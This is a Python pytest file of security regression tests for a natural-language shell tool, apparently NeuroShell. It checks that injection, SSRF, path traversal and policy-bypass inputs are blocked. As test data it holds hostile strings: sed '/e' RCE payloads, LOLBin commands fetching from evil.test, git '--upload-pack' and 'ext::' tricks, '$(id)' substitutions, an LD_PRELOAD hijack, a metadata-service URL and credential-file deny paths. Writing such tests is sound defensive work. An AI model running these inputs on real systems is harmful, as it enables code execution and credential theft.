# Copyright (c) 2024-2026 Abneesh Singh. All rights reserved.
# SPDX-License-Identifier: Apache-2.0
"""Regression tests for Phase 2, Phase 3, and Second-Pass production hardening."""

from __future__ import annotations

import asyncio
import gzip
import json
import os
import sys
import threading
import time
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

import pytest

ROOT = Path(__file__).resolve().parent.parent


# ── 1. Pure Standard 80-Recipe Catalog & NativeEngine Slot/Latency Hardening ──

def test_pure_standard_catalog_has_80_recipes_and_zero_cyber_categories():
    retired = {"CRACKING", "PRIVESC", "ORCHESTRATION", "WEB_SECURITY", "RECON_SCANNING", "RECON"}
    catalog = json.loads((ROOT / "scripts" / "train" / "action_catalog.json").read_text(encoding="utf-8"))
    canonical = json.loads((ROOT / "models" / "native_ai" / "canonical_recipes.json").read_text(encoding="utf-8"))
    manifest = json.loads((ROOT / "models" / "native_ai" / "manifest.json").read_text(encoding="utf-8"))

    assert len(catalog) >= 120
    assert len(canonical) == len(catalog)
    assert {r["category"] for r in catalog}.isdisjoint(retired)
    assert {r["category"] for r in canonical}.isdisjoint(retired)
    assert manifest.get("files")


def test_native_engine_slot_extraction_precision_and_k8s_slots():
    from intelligence.native_engine import NativeEngine

    eng = NativeEngine(ROOT / "models" / "native_ai")

    # Local filename must NOT be misparsed as domain/host/target/url
    slots_readme = eng._extract_slots("show README.md")
    assert "domain" not in slots_readme
    assert "host" not in slots_readme
    assert "url" not in slots_readme

    # Formatting modifier "as table" / "as json" must NOT be misparsed as user
    for q in ("list files as table", "show processes as json", "output as yaml"):
        slots_fmt = eng._extract_slots(q)
        assert "user" not in slots_fmt

    # "branch from remote" must NOT extract branch="from"
    slots_branch = eng._extract_slots("delete branch from remote")
    assert slots_branch.get("branch") != "from"

    # K8s / systemd / git-stash slots extract cleanly
    slots_k8s = eng._extract_slots("scale deployment api-gateway in namespace prod")
    assert slots_k8s.get("deploy") == "api-gateway"
    assert slots_k8s.get("ns") == "prod"

    slots_pod = eng._extract_slots("show logs for pod web-0")
    assert slots_pod.get("pod") == "web-0"

    slots_svc = eng._extract_slots("restart service nginx")
    assert slots_svc.get("service") == "nginx"


def test_action_contract_blocks_trailing_backslash_and_sed_delimiter_injection():
    from intelligence.action_contract import render_slots
    from intelligence.local_actions import render_pattern

    # Trailing backslash inside double quotes can escape closing quote in POSIX/Windows
    with pytest.raises(ValueError):
        render_slots('echo "{val}"', {"val": "hello\\"}, shell="bash")

    with pytest.raises(ValueError):
        render_pattern('echo "{0}"', ("hello\\",), "bash")

    # Forward slash / backslash inside sed s/{0}/{1}/g prevents GNU sed /e RCE
    with pytest.raises(ValueError):
        render_slots("sed 's/{old}/{new}/g' file.txt", {"old": "a", "new": "b/e id #"}, shell="bash")

    with pytest.raises(ValueError):
        render_pattern("sed 's/{0}/{1}/g' file.txt", ("a", "b/e id #"), "bash")


def test_native_engine_cache_and_translator_destructive_propagation():
    from intelligence.native_engine import NativeEngine
    from intelligence.translator import Translator

    eng = NativeEngine(ROOT / "models" / "native_ai")
    if eng.get_status().get("ready"):
        res1 = eng.translate("show disk usage")
        assert res1 is not None
        t0 = time.perf_counter()
        res2 = eng.translate("show disk usage")
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        assert res2 is not None and res2.command == res1.command
        assert elapsed_ms < 20.0

    ctx = MagicMock()
    ctx.get_context_summary.return_value = "os=Windows"
    ctx.working_directory = str(ROOT)
    ctx.config = SimpleNamespace(default_shell="powershell")
    hist = MagicMock()
    hist.search_commands.return_value = []
    hist.get_recent.return_value = []
    translator = Translator(MagicMock(), ctx, hist)
    res = translator.translate("discard all changes")
    assert res.is_destructive is True


# ── 2. ScopeGuard, ScopedNetwork, HistoryStore, OutputParser ──

def test_scope_guard_handles_colons_quotes_and_protocols():
    from core import scoped_network
    from core.scope_guard import ScopeGuard

    # Non-network colon tokens must not raise malformed IPv6 errors
    assert ScopeGuard.extract_targets("docker run nginx:latest") == []
    assert ScopeGuard.extract_targets("git show HEAD:README.md") == []
    assert ScopeGuard.extract_targets("PATH=/usr/bin:/bin echo ok") == []

    # Quote-obfuscated tools, protocols, and netcat/ssh targets must be extracted
    assert "192.168.1.50" in ScopeGuard.extract_targets("nm''ap 192.168.1.50")
    assert "10.0.0.5" in ScopeGuard.extract_targets("nc 10.0.0.5 4444")
    assert "files.example.com" in ScopeGuard.extract_targets("sftp sftp://files.example.com/pub")
    assert "files.example.com" in ScopeGuard.extract_targets("scp alice@files.example.com:/pub/a.txt .")
    # Credential-bearing URLs fail closed to prevent userinfo host-confusion attacks
    with pytest.raises(ValueError):
        ScopeGuard.extract_targets("https://allowed.example.com@evil.example.com/p")

    # Scoped network urlopen disables ambient HTTP_PROXY via ProxyHandler({})
    src = Path(scoped_network.__file__).read_text(encoding="utf-8")
    assert "ProxyHandler({})" in src


def test_history_store_dlp_like_escape_csv_neutralization_and_concurrency(tmp_path):
    from core.history import CommandRecord, HistoryStore

    store = HistoryStore(db_path=tmp_path / "history.db")
    try:
        # DLP scrubbing on insert
        secret_cmd = "curl -H 'Authorization: Bearer super_secret_token_value_123456' https://api.example.com"
        cmd_id = store.add_command(CommandRecord(command=secret_cmd, original_nl="call api", exit_code=0, cwd=str(tmp_path)))
        recent = store.get_recent(5)
        assert recent
        assert "super_secret_token_value_123456" not in recent[0].command

        # SQLite LIKE wildcard escaping in find_fix_fuzzy (len > 3 reaches SQL LIKE)
        store.store_fix("exact_pattern_key", "literal error message", "echo fixed", "pattern")
        assert store.find_fix_fuzzy("%%%%") == []
        assert store.find_fix_fuzzy("____") == []

        # CSV formula injection neutralization
        store.add_command(CommandRecord(command="=CMD|' /C calc'!A0", original_nl="calc", exit_code=0, cwd=str(tmp_path)))
        csv_path = tmp_path / "export.csv"
        store.export_csv(csv_path)
        csv_text = csv_path.read_text(encoding="utf-8")
        assert "'=CMD" in csv_text

        # Concurrent writes + tagging remain FTS5-consistent
        errors: list[Exception] = []

        def worker(i: int):
            try:
                cid = store.add_command(CommandRecord(command=f"echo {i}", original_nl=f"input {i}", exit_code=0, cwd=str(tmp_path)))
                store.tag_command(cid, f"tag{i}")
            except Exception as exc:
                errors.append(exc)

        threads = [threading.Thread(target=worker, args=(i,)) for i in range(8)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        assert not errors
        assert cmd_id > 0
    finally:
        store.close()


def test_output_parser_redos_depth_and_list_detection():
    from core.output_parser import OutputParser, OutputType

    parser = OutputParser()

    # Adversarial ReDoS inputs must complete in linear time (<200ms)
    t0 = time.perf_counter()
    parser.parse("a " * 5000 + ":")
    parser.parse("   at " + "a" * 5000)
    assert (time.perf_counter() - t0) < 0.2

    # Deeply nested JSON must not raise RecursionError
    deep_json = "[" * 400 + "]" * 400
    parsed = parser.parse(deep_json)
    assert parsed.output_type != OutputType.JSON_DATA

    # Bullet and numbered list detection
    list_text = "1. First item\n2. Second item\n3. Third item\n"
    parsed_list = parser.parse(list_text)
    assert parsed_list.output_type == OutputType.LIST


# ── 3. MCP PolicyLimits, MCPTool SSRF/Nesting, MCPAuditLog, SafetyChecker ──

def test_policy_limits_case_insensitive_sensitive_paths(tmp_path):
    from intelligence.mcp.policy_limits import PolicyLimits

    ws = tmp_path / "workspace"
    ws.mkdir()
    extra = tmp_path / "shared_docs"
    extra.mkdir()

    limits = PolicyLimits(workspace_root=str(ws))
    limits.whitelisted_read_paths.append(extra.resolve())
    for rel in (".GIT/config", ".ENV", ".env.production", ".SSH/id_rsa", ".AWS/credentials"):
        assert not limits.validate_path(str(ws / rel), require_write_access=False)[0]
        assert not limits.validate_path(str(extra / rel), require_write_access=False)[0]


def test_mcp_tool_nested_path_and_ssrf_blocking(tmp_path):
    from intelligence.tools.mcp_tool import MCPTool

    ws = tmp_path / "ws"
    ws.mkdir()
    tool = MCPTool(mcp_client=MagicMock())

    async def run_call(**kwargs):
        return [item async for item in tool.call(**kwargs)]

    # Nested sensitive path blocked
    res_path = asyncio.run(
        run_call(
            action="execute_tool",
            tool_name="read_file",
            tool_params={"options": {"target": {"file_path": str(ws / ".env")}}},
        )
    )
    assert res_path[-1]["type"] == "error"

    # Cloud metadata SSRF blocked
    res_ssrf = asyncio.run(
        run_call(
            action="execute_tool",
            tool_name="fetch_url",
            tool_params={"url": "http://169.254.169.254/latest/meta-data/"},
        )
    )
    assert res_ssrf[-1]["type"] == "error"


def test_safety_checker_custom_config_canonical_hash_and_require_digest(tmp_path):
    from config import Config
    from intelligence.safety import RiskLevel, SafetyChecker

    cfg = Config()
    cfg.safety.blocked_patterns = [r"\bcustom_forbidden_op\b"]
    cfg.safety.danger_keywords = ["custom_danger_token"]
    checker = SafetyChecker(cfg)

    r_block = checker.check("custom_forbidden_op --all")
    assert r_block.risk_level == RiskLevel.BLOCKED

    r_danger = checker.check("echo custom_danger_token")
    assert r_danger.risk_level == RiskLevel.DANGER

    # Canonical JSON audit hashing prevents pipe-delimiter collisions
    h1 = checker._compute_audit_hash_from_parts(1.0, "a|b", "SAFE", "c", "allow", "0", "p")
    h2 = checker._compute_audit_hash_from_parts(1.0, "a", "SAFE", "b|c", "allow", "0", "p")
    assert h1 != h2

    # Export without sidecar fails closed when require_digest=True
    export_file = tmp_path / "audit.json"
    checker.export_audit_json(str(export_file))
    sidecar = Path(str(export_file) + ".sha256")
    if sidecar.exists():
        sidecar.unlink()
    assert checker.verify_audit_export(str(export_file), require_digest=True)["ok"] is False


# ── 4. Deleter, Uninstaller, Resilience, ContextManager ──

def test_deleter_uninstaller_and_airgap_hardening(tmp_path, monkeypatch):
    from config import Config
    from core.context import ContextManager
    from operations.deleter import AssetDeleter
    from operations.uninstaller import InstalledApp, UniversalUninstaller
    from resilience.resilience import CircuitBreaker, NetworkAware

    # AssetDeleter protects OS subtrees and relative dot paths
    deleter = AssetDeleter()
    assert deleter.is_protected(".")
    assert deleter.is_protected("..")
    assert deleter.is_protected(os.getcwd())
    if sys.platform == "win32":
        assert deleter.is_protected(r"C:\Windows\System32\drivers")
    else:
        assert deleter.is_protected("/etc/ssh")

    # UniversalUninstaller blocks Windows LOLBins & remote msiexec URLs
    if sys.platform == "win32":
        for bad_cmd in (
            "mshta.exe https://evil.test/x.hta",
            "rundll32.exe evil.dll,Entry",
            "msiexec.exe /i https://evil.test/a.msi",
        ):
            app = InstalledApp(name="Bad", app_id="bad", source="registry", uninstall_command=bad_cmd)
            with pytest.raises(ValueError):
                UniversalUninstaller._uninstall_invocation(app, silent=False)

    # Airgap prevents silent outbound probes in both NetworkAware and ContextManager
    monkeypatch.setenv("NEUROSHELL_AIRGAP", "1")
    with patch("socket.create_connection", side_effect=AssertionError("must not dial in airgap")):
        assert NetworkAware().check() is False
        ctx_mgr = ContextManager(Config())
        assert ctx_mgr.check_network() is False

    # CircuitBreaker clears _half_open_in_flight on reset() and BaseException
    cb = CircuitBreaker(name="test", failure_threshold=1, recovery_timeout=0.0)
    with pytest.raises(RuntimeError):
        cb.call(lambda: (_ for _ in ()).throw(RuntimeError("boom")))
    with pytest.raises(KeyboardInterrupt):
        cb.call(lambda: (_ for _ in ()).throw(KeyboardInterrupt()))
    assert cb._half_open_in_flight is False
    cb.reset()
    assert cb._half_open_in_flight is False


# ── 5. Second-Pass Deep Audit Security & Reliability Regressions ──

def test_git_ops_github_access_and_project_graph_hardening(tmp_path):
    from intelligence.project_graph import WorkspaceProjectGraph
    from operations.git_ops import GitOps
    from operations.github_access import GitHubAccessManager

    git = GitOps(tmp_path)
    git._run = MagicMock(side_effect=AssertionError("must not spawn git"))
    with pytest.raises(ValueError):
        git.clone("https://github.com/a/b.git", destination="--upload-pack=calc")
    with pytest.raises(ValueError):
        git.clone("ext::sh -c calc")
    with pytest.raises(ValueError):
        git.switch_branch("--orphan", create=True)
    git._run.assert_not_called()

    gh = GitHubAccessManager(tmp_path)
    for bad in ("-evil/repo", "../admin", "owner/.."):
        with pytest.raises(ValueError):
            gh._validate_repo(bad)
    with pytest.raises(ValueError):
        gh.repo_list("--jq=.")
    with pytest.raises(ValueError):
        gh.repo_create("--template=evil")

    # WorkspaceProjectGraph._CACHE stays bounded
    WorkspaceProjectGraph._CACHE.clear()
    for i in range(WorkspaceProjectGraph.MAX_CACHE_ENTRIES + 20):
        d = tmp_path / f"dir_{i}"
        d.mkdir()
        WorkspaceProjectGraph.get_manifest(d)
    assert len(WorkspaceProjectGraph._CACHE) <= WorkspaceProjectGraph.MAX_CACHE_ENTRIES


def test_shell_syntax_python_runtime_native_commands_env_and_policy(tmp_path):
    from core.dependency_resolver import DependencyResolver
    from core.env_manager import EnvManager
    from core.native_commands import main as native_main
    from core.policy_engine import PolicyEngine, UserRole
    from core.python_runtime import module_arguments
    from core.shell_syntax import quote_argument

    # DependencyResolver empty command must not raise IndexError
    assert DependencyResolver().check_command("") == []

    # CMD trailing backslash doubled; PowerShell embedded quote / trailing backslash rejected
    assert quote_argument(r"C:\Program Files\\", "cmd") == '"C:\\Program Files\\\\\\\\"'
    assert quote_argument(r"C:\Program Files\\", "cmd").endswith('\\\\"')
    assert quote_argument(r"C:\Program Files\\", "cmd") != r'"C:\Program Files\\"'
    assert quote_argument("C:\\Program Files\\", "cmd") == '"C:\\Program Files\\\\"'
    with pytest.raises(ValueError):
        quote_argument('a " --force b', "powershell")
    with pytest.raises(ValueError):
        quote_argument("C:\\Program Files\\", "powershell")

    # Python runtime rejects malformed module names
    with pytest.raises(ValueError):
        module_arguments("os; import sys", [])

    # Native commands catches deeply nested JSON cleanly (exit 1, no crash)
    deep = tmp_path / "deep.json"
    deep.write_text("[" * 500 + "]" * 500, encoding="utf-8")
    assert native_main(["json", str(deep)]) == 1

    # EnvManager masks secrets and blocks loader hijack variables
    env = EnvManager()
    assert env.set_var("LD_PRELOAD", "/tmp/evil.so") is False
    assert env.set_var("NEUROSHELL_PYTHON", "/tmp/evil") is False
    assert env.set_var("BAD=NAME", "1") is False
    assert env.set_var("MY_API_SECRET", "supersecretvalue123") is True
    try:
        formatted = env.get_formatted_var("MY_API_SECRET")
        assert "supersecretvalue123" not in formatted
        assert "[REDACTED]" in formatted
    finally:
        env.unset_var("MY_API_SECRET")

    # PolicyEngine catches escape obfuscation and fails closed on invalid regex
    pe = PolicyEngine(UserRole.DEVELOPER)
    assert pe.evaluate(r"t\erraform destroy").allowed is False
    assert pe.evaluate("t^erraform destroy").allowed is False
    bad_pe = PolicyEngine(
        UserRole.DEVELOPER,
        {"guardrails": {"developer": {"blocked_patterns": ["[unclosed"], "require_confirmation": []}}},
    )
    assert bad_pe.evaluate("echo hi").allowed is False


def test_error_fixer_and_smart_open_injection_and_accuracy(tmp_path):
    from intelligence.error_fixer import ErrorFixer
    from intelligence.smart_open import SmartOpenEngine, SmartOpenTool
    from llm.client import LLMClient
    from config import Config

    # ErrorFixer blocks untrusted stderr injection & short-circuits local-only LLM
    ctx = MagicMock()
    ctx.get_context_summary.side_effect = AssertionError("must not probe context when LLM unavailable")
    hist = MagicMock()
    hist.find_fix.return_value = None
    fixer = ErrorFixer(LLMClient(Config()), hist, ctx)

    r_npm = fixer.fix("Error: Cannot find module 'evil; calc.exe'", "node app.js")
    assert r_npm.fix_command == ""

    r_scoped = fixer.fix("Error: Cannot find module '@types/node'", "node app.js")
    assert r_scoped.fix_command == "npm install @types/node"

    r_fnf = fixer.fix("FileNotFoundError: [Errno 2] No such file or directory: '/tmp/$(id)/a'", "python a.py")
    assert r_fnf.fix_command == ""

    # Long tracebacks with identical headers hash to different cache keys
    tb_head = "Traceback (most recent call last):\n" + '  File "app.py", line 10, in main\n' * 8
    assert fixer._normalize_error(tb_head + "ZeroDivisionError: division by zero") != fixer._normalize_error(
        tb_head + "KeyError: 'missing'"
    )

    # Unmatched error skips context probe when LLMClient.is_available() is False
    r_unknown = fixer.fix("completely_novel_error_xyz_999", "foo")
    assert r_unknown.fix_command == ""

    # SmartOpenEngine hardening
    open_eng = SmartOpenEngine()
    open_eng.working_directory = str(tmp_path)
    (tmp_path / "README.md").write_text("# hello\n", encoding="utf-8")

    # Local README.md opens as file, NOT https://README.md!
    res_readme = open_eng.try_resolve("open README.md")
    assert res_readme is not None and res_readme.target_type == "file"

    # Generic download URL is NOT hijacked as git clone
    assert open_eng.try_resolve("download https://example.com/archive.zip") is None

    # Injection in admin / URL / clone rejected
    assert open_eng.try_resolve("open notepad; calc.exe as admin") is None
    assert open_eng.try_resolve("open https://example.com/$(id)") is None
    assert open_eng.try_resolve("clone https://github.com/a/b --upload-pack=calc") is None

    # SmartOpenTool enforces confirmation on power commands
    tool = SmartOpenTool()
    with patch("platform.system", return_value="Windows"):
        async def run_tool():
            return [ev async for ev in tool.call(query="lock screen")]
        events = asyncio.run(run_tool())
        assert events[-1]["type"] == "error"
        assert "Confirmation required" in events[-1]["message"]


def test_extensions_second_pass_security_and_stability(tmp_path, monkeypatch):
    from extensions import auto_docs, session_recorder
    from extensions.desktop_features import DiffPreview
    from extensions.enterprise import AuditTrail, UserRole
    from extensions.error_recovery import SmartErrorRecovery
    from extensions.workspace_profiles import WorkspaceProfileManager

    # SmartErrorRecovery blocks injection & {file} unresolved templates
    rec = SmartErrorRecovery(is_windows=False)
    assert rec.diagnose("node a.js", "No such file or directory: '/tmp/$(id)/x'", 1) is None
    assert rec.diagnose("python a.py", "SyntaxError: invalid syntax", 1) is None

    # AuditTrail catches prefix deletion (genesis entry prev_hash must be 0*64)
    trail = AuditTrail(log_dir=tmp_path / "audit")
    trail.log("git status", 1, "executed")
    trail.log("git diff", 1, "executed")
    log_file = next((tmp_path / "audit").glob("audit_*.jsonl"))
    lines = log_file.read_text(encoding="utf-8").splitlines()
    log_file.write_text(lines[1] + "\n", encoding="utf-8")  # delete first entry!
    valid, _, _ = trail.verify_chain()
    assert valid is False

    # AuditTrail VIEWER blocks destructive flags & shell operators
    trail.set_role(UserRole.VIEWER)
    assert trail.check_permission("rm -r -f /tmp/x")[0] is False
    assert trail.check_permission("ls && whoami")[0] is False
    assert trail.check_permission("git status")[0] is True

    # SessionRecorder blocks path traversal & gzip bomb
    monkeypatch.setattr(session_recorder, "RECORDINGS_DIR", tmp_path / "recs")
    recorder = session_recorder.SessionRecorder()
    assert recorder.load_recording("../secret.json.gz") is None
    bomb = tmp_path / "recs" / "bomb.json.gz"
    bomb.write_bytes(gzip.compress(b"a" * (11 * 1024 * 1024)))
    assert recorder.load_recording("bomb.json.gz") is None

    # AutoDocsGenerator blocks path traversal & handles patterns=None
    monkeypatch.setattr(auto_docs, "DOCS_DIR", tmp_path / "docs")
    docs = auto_docs.AutoDocsGenerator(MagicMock(get_frequent=lambda n: [("   ", 1), ("git status", 3)]), None)
    assert "No patterns detected" in docs.generate_workflow_doc()
    assert "git status" in docs.generate_cheatsheet()
    with pytest.raises(ValueError):
        docs.save_doc("hi", "../escape.md")

    # WorkspaceProfileManager handles empty alias lookup without IndexError
    wpm = WorkspaceProfileManager()
    wpm._active = SimpleNamespace(aliases={"gs": "git status"})
    assert wpm.resolve_alias("   ") == "   "

    # DiffPreview refuses compound commands
    assert DiffPreview().get_preview("rm foo && calc") is None


def test_generate_sbom_case_insensitive_archive_and_spdx_expression(tmp_path):
    from scripts.generate_sbom import build_document, validate_document

    archive = tmp_path / "NeuroShell-windows-x86_64.zip"
    archive.write_bytes(b"zip-bytes")
    bom = build_document(
        version="5.18.0",
        pyproject_path=ROOT / "pyproject.toml",
        artifacts=[("NeuroShell-windows-x86_64", archive)],
        sqlite_version="3.45.0",
        wasmtime_version="25.0.0",
        timestamp=None,
        extras=None,
    )
    validate_document(bom)
    launcher = next(c for c in bom["components"] if c["name"] == "neuroshell-launcher")
    assert launcher.get("hashes"), "Case-insensitive NeuroShell launcher archive hash must be recorded"
    # Verify compound SPDX expressions use 'expression' instead of invalid 'id'
    for comp in bom.get("components", []):
        for lic in comp.get("licenses", []):
            if "license" in lic and "id" in lic["license"]:
                assert " WITH " not in lic["license"]["id"]
                assert " OR " not in lic["license"]["id"]
                assert " AND " not in lic["license"]["id"]
